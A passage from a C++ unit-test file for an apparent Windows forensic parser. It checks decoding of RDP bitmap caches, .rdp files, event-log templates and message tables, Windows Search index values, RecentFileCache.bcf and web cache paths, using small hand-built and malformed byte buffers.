			for (int i = 0; i < 4; ++i) cache.push_back(0);
			cache.push_back((uint8_t)w); cache.push_back((uint8_t)(w >> 8));
			cache.push_back((uint8_t)h); cache.push_back((uint8_t)(h >> 8));
			for (int p = 0; p < 4 * w * h; ++p) cache.push_back((uint8_t)(first + p));
		};
		tile(0xBFB017F6u, 2, 1, 10);
		tile(0x80BF8DA0u, 1, 2, 50);
		uint32_t version = 0;
		std::vector<RdpCacheTile> tiles;
		const bool decoded = decodeRdpBitmapCache(cache, version, tiles);
		check(decoded && version == 6 && tiles.size() == 2 && tiles[0].key1 == 0xBFB017F6u && tiles[0].width == 2
		      && tiles[0].height == 1 && tiles[0].pixels.size() == 8 && tiles[0].pixels[0] == 10
		      && tiles[1].height == 2 && tiles[1].pixels[7] == 57,
		      "rdp cache: header, two tiles of their own sizes, pixels where the file has them");
		std::vector<uint8_t> cut(cache.begin(), cache.end() - 3);
		std::vector<RdpCacheTile> partial;
		check(decodeRdpBitmapCache(cut, version, partial) && partial.size() == 1,
		      "rdp cache: a tile cut by the end of the file ends the reading, the tiles before it kept");
		std::vector<RdpCacheTile> none;
		std::vector<uint8_t> other(cache);
		other[0] = 'X';
		check(!decodeRdpBitmapCache(other, version, none) && none.empty(), "rdp cache: a file without the header refused");
		// The 1 x 2 tile as a BMP: rows from the bottom — the second row first.
		const std::vector<uint8_t> bmp = rdpTileBmp(tiles[1]);
		check(bmp.size() == 54 + 8 && bmp[0] == 'B' && bmp[1] == 'M' && bmp[28] == 32 && bmp[54] == 54 && bmp[58] == 50,
		      "rdp cache: a tile as a 32-bit BMP, its rows from the bottom");
		Json settings = Json::obj();
		parseRdpFile(L"screen mode id:i:2\r\nfull address:s:srv.example:3389\r\nusername:s:CORP\\admin\r\nnot a setting\r\n", settings);
		const Json* address = settings.find(L"FullAddress");
		const Json* user = settings.find(L"Username");
		check(address && address->text() == L"srv.example:3389" && user && user->text() == L"CORP\\admin"
		      && settings.find(L"ScreenModeId") && settings.size() == 3,
		      "rdp file: name:type:value lines, a value holding colons kept whole, other lines ignored");
		check(isIncomingRdpEvent(L"Microsoft-Windows-TerminalServices-RemoteConnectionManager/Operational", 1149, L"")
		      && isIncomingRdpEvent(L"Security", 4624, L"10") && !isIncomingRdpEvent(L"Security", 4624, L"3")
		      && isIncomingRdpEvent(L"Security", 4778, L"") && !isIncomingRdpEvent(L"System", 1149, L"")
		      && !isIncomingRdpEvent(L"Microsoft-Windows-TerminalServices-LocalSessionManager/Operational", 42, L""),
		      "rdp server: the RDP events of their logs kept, Security's logons of type 10 only");
	}
	{
		/* A WEVT_TEMPLATE whose EVNT block, like AppReadiness.dll's, has data
		   after its 48-byte descriptors: its declared size is not 16 + 48 x
		   count. A step deduced from that size read every descriptor after the
		   first at the wrong place (B-023). */
		std::vector<uint8_t> d(64, 0);
		auto put32 = [&](size_t at, uint32_t v) { for (int i = 0; i < 4; ++i) d[at + i] = (uint8_t)(v >> (8 * i)); };
		memcpy(d.data(), "CRIM", 4);
		put32(12, 1);                    // one provider
		put32(32, 40);                   // its WEVT at 40 (GUID at 16 left zero)
		memcpy(d.data() + 40, "WEVT", 4);
		put32(52, 1);                    // one descriptor
		put32(60, 64);                   // EVNT at 64
		const uint32_t events = 3, trailing = 12;
		d.resize(64 + 16 + events * 48 + trailing, 0);
		memcpy(d.data() + 64, "EVNT", 4);
		put32(68, 16 + events * 48 + trailing);
		put32(72, events);
		for (uint32_t n = 0; n < events; ++n) {
			const size_t at = 80 + n * 48;
			d[at] = (uint8_t)(n + 1);                // identifier, version 0
			put32(at + 16, 0xB0000000u + n + 1);   // message identifier
		}
		for (uint32_t k = 0; k < trailing; ++k) d[80 + events * 48 + k] = 0xEE;
		const uint8_t accented[] = { 'd', 'o', 'n', 'n', 0xC3, 0xA9, 'e', 's', ' ', 0xF0, 0x9F, 0x98, 0x80, ' ', 0xC3, 'x', 0xE2, 0x82 };
		check(utf8ToWide(accented, sizeof accented) == std::wstring(L"donn\u00e9es \xD83D\xDE00 \xFFFDx\xFFFD\xFFFD"),
		      "utf8ToWide: accent, character beyond U+FFFF as a surrogate pair, malformed bytes as U+FFFD");
		// A MESSAGETABLE of two entries: one UTF-16 (flag 1), one UTF-8 (flag 2).
		std::vector<uint8_t> table = { 1, 0, 0, 0,  1, 0, 0, 0,  2, 0, 0, 0,  16, 0, 0, 0 };
		const std::vector<uint8_t> unicode = { 12, 0, 1, 0, 'O', 0, 'K', 0, 0, 0, 0, 0 };
		const std::vector<uint8_t> utf8 = { 12, 0, 2, 0, 'd', 0xC3, 0xA9, 'j', 0xC3, 0xA0, 0, 0 };
		table.insert(table.end(), unicode.begin(), unicode.end());
		table.insert(table.end(), utf8.begin(), utf8.end());
		TableMessages messages;
		check(messages.analyse(table) == 2 && messages.text(1) == L"OK" && messages.text(2) == L"d\u00e9j\u00e0",
		      "message table: UTF-16 and UTF-8 entries decoded");
		{
			/* Template items and a value map, laid out as Windows 11's
			   providers have them (measured on Kernel-Power): the event's
			   template at 20 in its descriptor, the item's map at 8, the MAPS
			   offset array of one entry per map, a VMAP header of 20 bytes. */
			std::vector<uint8_t> w(64, 0);
			auto at32 = [&](size_t at, uint32_t v) { if (w.size() < at + 4) w.resize(at + 4, 0); for (int i = 0; i < 4; ++i) w[at + i] = (uint8_t)(v >> (8 * i)); };
			memcpy(w.data(), "CRIM", 4);
			at32(12, 1); at32(32, 40);
			memcpy(w.data() + 40, "WEVT", 4);
			at32(52, 2); at32(60, 80); at32(68, 200);              // EVNT at 80, MAPS at 200
			w.resize(400, 0);
			memcpy(w.data() + 80, "EVNT", 4); at32(84, 16 + 48); at32(88, 1);
			w[96] = 7; at32(96 + 16, 0x30); at32(96 + 20, 300);    // event 7 v0, message 0x30, template at 300
			memcpy(w.data() + 200, "MAPS", 4); at32(204, 52); at32(208, 1); at32(212, 216);
			memcpy(w.data() + 216, "VMAP", 4); at32(220, 36); at32(232, 2);
			at32(236, 0); at32(240, 0x10); at32(244, 2); at32(248, 0x12);   // 0 -> Connected, 2 -> Disconnected
			memcpy(w.data() + 300, "TEMP", 4); at32(308, 2); at32(316, 340);
			w[344] = 0x08; w[345] = 0x08; at32(348, 216);           // item 0: UInt32 with the map
			w[364] = 0x15;                                          // item 1: HexInt64
			const std::vector<uint8_t> labels = { 2, 0, 0, 0,  0x10, 0, 0, 0,  0x10, 0, 0, 0,  28, 0, 0, 0,
			                                      0x12, 0, 0, 0,  0x12, 0, 0, 0,  36, 0, 0, 0,
			                                      8, 0, 2, 0, 'O', 'n', 0, 0,  12, 0, 2, 0, 'O', 'f', 'f', '\r', '\n', 0, 0, 0 };
			TableMessages labelTable;
			WevtMetadata typed;
			const bool parsed = typed.analyse(w, L"") == 1 && labelTable.analyse(labels) == 2;
			const std::vector<WevtItem>* items = typed.items(7, 0);
			const SystemMessages none;
			check(parsed && items && items->size() == 2
			      && formatItemValue((*items)[0], typed.valueMap((*items)[0].map), labelTable, none, L"2") == L"Off"
			      && formatItemValue((*items)[0], typed.valueMap((*items)[0].map), labelTable, none, L"5") == L"5"
			      && formatItemValue((*items)[1], typed.valueMap((*items)[1].map), labelTable, none, L"0x3e7") == L"0x3E7",
			      "wevt: template items read, a value map's label shown, an unmapped value kept, hexadecimal in upper case");
			// A MESSAGETABLE of UTF-16 entries, one block per message.
			auto messageTable = [](const std::vector<std::pair<uint32_t, std::wstring>>& entries) {
				std::vector<uint8_t> t(4 + entries.size() * 12, 0);
				auto at32 = [&](size_t at, uint32_t v) { for (int i = 0; i < 4; ++i) t[at + i] = (uint8_t)(v >> (8 * i)); };
				at32(0, (uint32_t)entries.size());
				for (size_t b = 0; b < entries.size(); ++b) {
					at32(4 + b * 12, entries[b].first); at32(8 + b * 12, entries[b].first); at32(12 + b * 12, (uint32_t)t.size());
					const std::wstring text = entries[b].second + L"\r\n";
					const size_t length = 4 + (text.size() + 1) * 2;
					t.push_back((uint8_t)length); t.push_back((uint8_t)(length >> 8)); t.push_back(1); t.push_back(0);
					for (wchar_t c : text) { t.push_back((uint8_t)c); t.push_back((uint8_t)(c >> 8)); }
					t.push_back(0); t.push_back(0);
				}
				return t;
			};
			TableMessages errors, ntStatus;
			errors.analyse(messageTable({ { 0, L"L'opération a réussi." }, { 2, L"Le fichier spécifié est introuvable." },
			                              { 5, L"Accès refusé." }, { 87, L"Paramètre incorrect." },
			                              { 0x80070005u, L"Erreur d'accès général refusé" }, { 0x80073CF1u, L"Le package est introuvable." } }));
			ntStatus.analyse(messageTable({ { 0, L"STATUS_SUCCESS" } }));
			SystemMessages system;
			system.errors = &errors;
			system.ntStatus = &ntStatus;
			auto typedAs = [](uint8_t in, uint8_t out) { WevtItem i; i.inType = in; i.outType = out; return i; };
			check(formatItemValue(typedAs(0x08, 0x1E), nullptr, labelTable, system, L"87") == L"Paramètre incorrect."
			      && formatItemValue(typedAs(0x07, 0x20), nullptr, labelTable, system, L"-2147009295") == L"Le package est introuvable."
			      && formatItemValue(typedAs(0x08, 0x20), nullptr, labelTable, system, L"0x80070002") == L"Le fichier spécifié est introuvable."
			      && formatItemValue(typedAs(0x07, 0x20), nullptr, labelTable, system, L"-1") == L"Unknown HResult Error code: 0xefffffff"
			      && formatItemValue(typedAs(0x08, 0x20), nullptr, labelTable, system, L"2147942405") == L"Accès refusé."
			      && formatItemValue(typedAs(0x08, 0x1F), nullptr, labelTable, system, L"0") == L"STATUS_SUCCESS"
			      && formatItemValue(typedAs(0x10, 0x13), nullptr, labelTable, system, L"0x1b3c") == L"0x1b3c"
			      && formatItemValue(typedAs(0x08, 0x12), nullptr, labelTable, system, L"2147746053") == L"0x80040105"
			      && formatItemValue(typedAs(0x07, 0x12), nullptr, labelTable, system, L"-2147221243") == L"0x80040105"
			      && formatItemValue(typedAs(0x08, 0x1D), nullptr, labelTable, system, L"2147746053") == L"0x80040105"
			      && formatItemValue(typedAs(0x14, 0x1E), nullptr, labelTable, system, L"0x80070002") == L"Le fichier spécifié est introuvable."
			      && formatItemValue(typedAs(0x0E, 0x0F), nullptr, labelTable, system, L"A57F6B1D") == L"0xA57F6B1D"
			      && formatItemValue(typedAs(0x0E, 0x19), nullptr, labelTable, system, L"0200E3817F0000010000000000000000") == L"127.0.0.1:58241",
			      "wevt: error codes by the system's text (Win32, HRESULT, its Win32 family, unknown, NTSTATUS), ErrorCode and integer in hexadecimal, pointer kept, binary and socket address");
			/* As the messages show them (measured): a double with 15 significant
			   digits (ReadyBoost 1015, Vista and Windows 11); a win:ErrorCode in
			   decimal under Vista (UMDF 2105), in hexadecimal under Windows 7;
			   a pointer in hexadecimal under both (UMDF 2101's %8). */
			check(formatItemValue(typedAs(0x0C, 0x00), nullptr, labelTable, system, L"17.469029324133604") == L"17.4690293241336"
			      && formatItemValue(typedAs(0x0C, 0x00), nullptr, labelTable, system, L"0") == L"0"
			      && formatItemValue(typedAs(0x08, 0x1D), nullptr, labelTable, system, L"3221225659", true) == L"3221225659"
			      && formatItemValue(typedAs(0x08, 0x1D), nullptr, labelTable, system, L"3221225659") == L"0xC00000BB"
			      && formatItemValue(typedAs(0x10, 0x13), nullptr, labelTable, system, L"0x0", true) == L"0x0",
			      "wevt: a double with 15 significant digits; Vista's win:ErrorCode in decimal, a pointer in hexadecimal");
			// A bitmap: the flags set, labelled, joined by commas; 0 by the map's label of 0.
			WevtValueMap flags;
			flags.bitmap = true;
			flags.labels = { { 0x0, 0x10 }, { 0x10, 0x12 }, { 0x4000000, 0x10 } };
			check(formatItemValue(typedAs(0x08, 0x08), &flags, labelTable, system, L"67108880") == L"Off,On"
			      && formatItemValue(typedAs(0x08, 0x08), &flags, labelTable, system, L"0") == L"0"
			      && formatItemValue(typedAs(0x08, 0x08), &flags, labelTable, system, L"1") == L"1",
			      "wevt: a bitmap's labels of the flags set, comma-joined; zero and no flag known: the value");
		}
		WevtMetadata meta;
		check(meta.analyse(d, L"") == 3 && meta.messageId(1, 0) == 0xB0000001u && meta.messageId(2, 0) == 0xB0000002u
		      && meta.messageId(3, 0) == 0xB0000003u,
		      "wevt: three 48-byte descriptors read, data after them in the block ignored");
	}
	{
		// Property-store values as Windows 11's Windows.db stores them (measured on the test VM).
		Json o = Json::obj();
		auto text = [&](const wchar_t* k) { const Json* v = o.find(k); return v ? v->text() : std::wstring(L"<absent>"); };
		addSearchBlob(o, L"DateModified", 64, { 0x77, 0xDB, 0xD2, 0x8C, 0xC4, 0xAD, 0xDC, 0x01 });   // VT_FILETIME
		addSearchBlob(o, L"Size", 21, { 0x22, 0x0B, 0, 0, 0, 0, 0, 0 });                              // VT_UI8: 2850
		addSearchBlob(o, L"VolumeId", 72, { 0xFA, 0x16, 0xCA, 0x3D, 0xCE, 0x6C, 0x46, 0x15,
		                                    0x9B, 0x57, 0x1D, 0x64, 0x41, 0xCB, 0x04, 0x88 });   // VT_CLSID
		addSearchBlob(o, L"Kind", 65, { 'f', 0, 'o', 0, 'l', 0, 'd', 0, 'e', 0, 'r', 0 });      // UTF-16, no terminator
		addSearchBlob(o, L"Keywords", 0x101F, { 'a', 0, 0, 0, 'b', 0, 0, 0 });                   // VT_VECTOR | VT_LPWSTR
		addSearchBlob(o, L"Odd", 65, { 'f', 0, 'o' });                                           // odd size: not UTF-16
		addSearchBlob(o, L"Zero", 64, { 0, 0, 0, 0, 0, 0, 0, 0 });                               // a zero date: nothing
		// B-082: a lone surrogate is not text; the index's MD5 is bytes even when they read as UTF-16.
		addSearchBlob(o, L"Lone", 65, { 0xC0, 0xD9, 'a', 0 });                                    // high surrogate, no low one
		addSearchBlob(o, L"Pair", 65, { 0x3D, 0xD8, 0x00, 0xDE });                                // U+1F600, a valid pair
		addSearchBlob(o, L"InvertedOnlyMD5", 65, { 0x63, 0xCF, 0xA8, 0x1E, 0x66, 0xCD, 0xE6, 0xE3 });   // "읣Ẩ쵦" as UTF-16
		const Json* keywords = o.find(L"Keywords");
		check(text(L"DateModifiedUtc").compare(0, 19, L"2026-03-06T23:54:20") == 0 && text(L"Size") == L"2850"
		      && text(L"VolumeId") == L"{3DCA16FA-6CCE-1546-9B57-1D6441CB0488}" && text(L"Kind") == L"folder"
		      && keywords && keywords->size() == 2 && text(L"Odd") == L"66006F" && !o.find(L"ZeroUtc"),
		      "search index: FILETIME, VT_UI8, CLSID, UTF-16 text and vector decoded; odd blob in hex; zero date left out");
		check(text(L"Lone") == L"C0D96100" && text(L"Pair") == L"\U0001F600" && text(L"InvertedOnlyMD5") == L"63CFA81E66CDE6E3",
		      "search index: a lone surrogate in hex, a surrogate pair kept; InvertedOnlyMD5 always in hex (B-082)");
	}
	{
		/* Windows 7's index (SystemIndex_0A): two AutoSummary values as the
		   test VM's Windows.edb holds them. The first is in runs (form 0),
		   one of them the right quotation mark U+2019 of "opponent’s"; the
		   second one byte per character (form 1), the harness's witness. */
		const std::vector<uint8_t> runs = {
			0xB3, 0x91, 0x02, 0x43, 0xD9, 0x6E, 0x69, 0x7B, 0x9B, 0x7C, 0x62, 0x6B, 0x9F, 0x6F, 0x62, 0x6B,
			0xD0, 0x63, 0x7B, 0x75, 0x87, 0x67, 0x62, 0x60, 0xCA, 0x6C, 0x7F, 0x79, 0xD6, 0x3C, 0x79, 0x7B,
			0xFE, 0x45, 0x02, 0x49, 0xF1, 0x04, 0x65, 0x4A, 0xFE, 0x5B, 0x59, 0x00, 0xBF, 0x7C, 0x42, 0x4B,
			0xFA, 0x10, 0x53, 0x51, 0xE6, 0x5D, 0x58, 0x41, 0xFF, 0x18, 0x4E, 0x56, 0xEA, 0x1C, 0x5D, 0x55,
			0x9E, 0x30, 0x37, 0x32, 0x92, 0x36, 0x6A, 0x62, 0x94, 0x3A, 0x6A, 0x2D, 0x90, 0x21, 0x3E, 0x2F,
			0x97, 0x35, 0x72, 0x37, 0x80, 0x35, 0x3F, 0x3C, 0x98, 0x2C, 0x7A, 0x3F, 0xCF, 0x3A, 0x2C, 0x33,
			0xB6, 0x0E, 0x06, 0x48, 0xF7, 0x30, 0x0E, 0x07, 0xFB, 0x1F, 0x03, 0x00, 0xB1, 0x09, 0x1C, 0x4A,
			0xAA, 0x03, 0x52, 0x02, 0xAF, 0x11, 0x56, 0x14, 0xA2, 0x0A, 0x09, 0x0A, 0xEF, 0x08, 0x11, 0x5A,
			0x50, 0xE1, 0xF2, 0xF2, 0x42, 0xF6, 0xE3, 0xA2, 0x4F, 0xE0, 0xEF, 0xAE, 0x50, 0xFC, 0xFE, 0xE5,
			0x4D, 0xF5, 0xFC, 0xE2, 0x26, 0xB4, 0x8F, 0x95, 0x2B, 0xEB, 0xBA, 0xF5, 0x46, 0xF2, 0xF9, 0xB4
		};
		const std::vector<uint8_t> bytes = {
			0x28, 0x77, 0x63, 0x65, 0x5E, 0x61, 0x67, 0x70, 0x42, 0x60, 0x7D, 0x67, 0x51, 0x62, 0x6B, 0x79,
			0x4A, 0x22, 0x22, 0x24, 0x0B, 0x25, 0x26, 0x23, 0x04, 0x28, 0x23, 0x2D, 0x0C, 0x2C, 0x2A, 0x3A,
			0x6A, 0x4F, 0x4C, 0x52, 0x68, 0x4A, 0x53, 0x02, 0x65, 0x5D, 0x0A, 0x4A, 0x6A, 0x4F, 0x5B, 0x47,
			0x7C, 0x5E, 0x46, 0x16, 0x69, 0x51, 0x5B, 0x5D, 0x78, 0x56
		};
		// The obfuscation is its own inverse: values built here, decoded, encoded so.
		auto encode = [](std::vector<uint8_t> v) {
			const uint32_t mask = 0x05000113u ^ (uint32_t)v.size();
			for (size_t i = 0; i < v.size(); ++i) v[i] ^= (uint8_t)(mask >> (8 * (i & 3))) ^ (uint8_t)i;
			return v;
		};
		const std::vector<uint8_t> cut = encode({ 0x00, 0x05, 0x00, 'a', 'b' });   // a run of 5, 2 there
		const std::vector<uint8_t> unknown = encode({ 0x02, 'a', 'b' });           // a form not known
		std::wstring a, b, c, d;
		check(decodeSearchText(runs, a) && a.compare(0, 10, L"Enjoy the ") == 0 && a.find(L"opponent\u2019s king.") != std::wstring::npos
		      && decodeSearchText(bytes, b) && b == L"wacsearchwitness20261015093904 contenu du document temoin",
		      "search index: Windows 7's text decoded, in runs and one byte per character");
		check(!decodeSearchText(cut, c) && !decodeSearchText(unknown, d),
		      "search index: Windows 7's text with a run past its end, or of another form, decoded");
	}
	{
		/* UserData whose values are attributes before child elements: UMDF's
		   event 2004 as Windows 7 renders it (measured). Windows' message is
		   "loading driver %4 at level %3 for device %1": the attributes come
		   first, the namespace declarations are none. */
		const std::unique_ptr<XmlNode> root = xmlParse(
			L"<Event xmlns='http://schemas.microsoft.com/win/2004/08/events/event'><System><EventID>2004</EventID></System>"
			L"<UserData><UMDFHostAddDeviceBegin instance='WPDBUSENUMROOT\\UMB\\2&amp;37C186B' lifetime='{16C46B32-D0DF-4BA1-8AA2-4D7F005CBA1B}'"
			L" xmlns:auto-ns2='http://schemas.microsoft.com/win/2004/08/events' xmlns='http://www.microsoft.com/DriverFrameworks/UserMode/Event'>"
			L"<Level>0</Level><Service>WpdFs</Service><DriverClsid>{112DE495-AC4C-46F8-B663-6A4266C53313}</DriverClsid>"
			L"</UMDFHostAddDeviceBegin></UserData></Event>", true);
		const std::vector<std::wstring> expected = { L"WPDBUSENUMROOT\\UMB\\2&37C186B", L"{16C46B32-D0DF-4BA1-8AA2-4D7F005CBA1B}",
		                                             L"0", L"WpdFs", L"{112DE495-AC4C-46F8-B663-6A4266C53313}" };
		bool read = false;
		if (root) {
			const Event e(*root, L"Microsoft-Windows-DriverFrameworks-UserMode/Operational", 1, L"x.evtx");
			read = e.rawValues == expected && e.rawNames.size() == 5 && e.rawNames[0] == L"instance" && e.rawNames[3] == L"Service";
		}
		check(read, "events: UserData's attributes read first, in order, without the namespace declarations");
	}
	{
		/* RecentFileCache.bcf of the Windows 7 VM: its header and first path,
		   as Windows wrote them; then a second path whose count passes the
		   file's end, which ends the reading with the first one kept. */
		std::vector<uint8_t> bytes = {
			0xFE, 0xFF, 0xEE, 0xFF, 0x11, 0x22, 0x00, 0x00, 0x03, 0x00, 0x00, 0x00, 0x01, 0x00, 0x00, 0x00, 0x0D, 0x0B, 0x1D, 0x9E,
			0x22, 0x00, 0x00, 0x00 };
		for (const wchar_t c : std::wstring(L"c:\\windows\\system32\\sdiagnhost.exe")) { bytes.push_back((uint8_t)c); bytes.push_back(0); }
		bytes.push_back(0);
		bytes.push_back(0);
		std::vector<std::wstring> paths;
		check(decodeRecentFileCache(bytes, paths) && paths == std::vector<std::wstring>{ L"c:\\windows\\system32\\sdiagnhost.exe" },
		      "RecentFileCache.bcf: the path of Windows 7 read");
		std::vector<uint8_t> forged = bytes;
		for (const uint8_t b : { 0xFF, 0xFF, 0xFF, 0x7F, 0x61, 0x00 }) forged.push_back(b);   // 2^31 characters, one there
		std::vector<uint8_t> foreign = bytes;
		foreign[0] = 0x00;
		check(decodeRecentFileCache(forged, paths) && paths.size() == 1 && !decodeRecentFileCache(foreign, paths) && paths.empty(),
		      "RecentFileCache.bcf: a forged count read past the file, or a file without the signature decoded");
	}
	check(webCacheFile(L"C:\\c\\IE\\", L"L4YBWS0NA4VP7Z24E5E1CFPFBODANLF1", 3, L"wac[1].hta") == L"C:\\c\\IE\\E5E1CFPF\\wac[1].hta"
	      && webCacheFile(L"C:\\c\\IE\\", L"L4YBWS0NA4VP7Z24E5E1CFPFBODANLF1", 4, L"x") == L"C:\\c\\IE\\BODANLF1\\x"
	      && webCacheFile(L"C:\\c\\IE\\", L"L4YBWS0NA4VP7Z24E5E1CFPFBODANLF1", 5, L"x").empty()
	      && webCacheFile(L"C:\\c\\IE\\", L"L4YBWS0N", 0, L"x").empty() && webCacheFile(L"C:\\c\\IE\\", L"L4YBWS0N", 1, L"").empty(),
	      "webcache: the cached file found by its subfolder, indexed from 1; outside the list, none");
	std::printf("%llu check(s), %llu failure(s)\n", g_checks, g_failures);
	return g_failures ? 1 : 0;
}
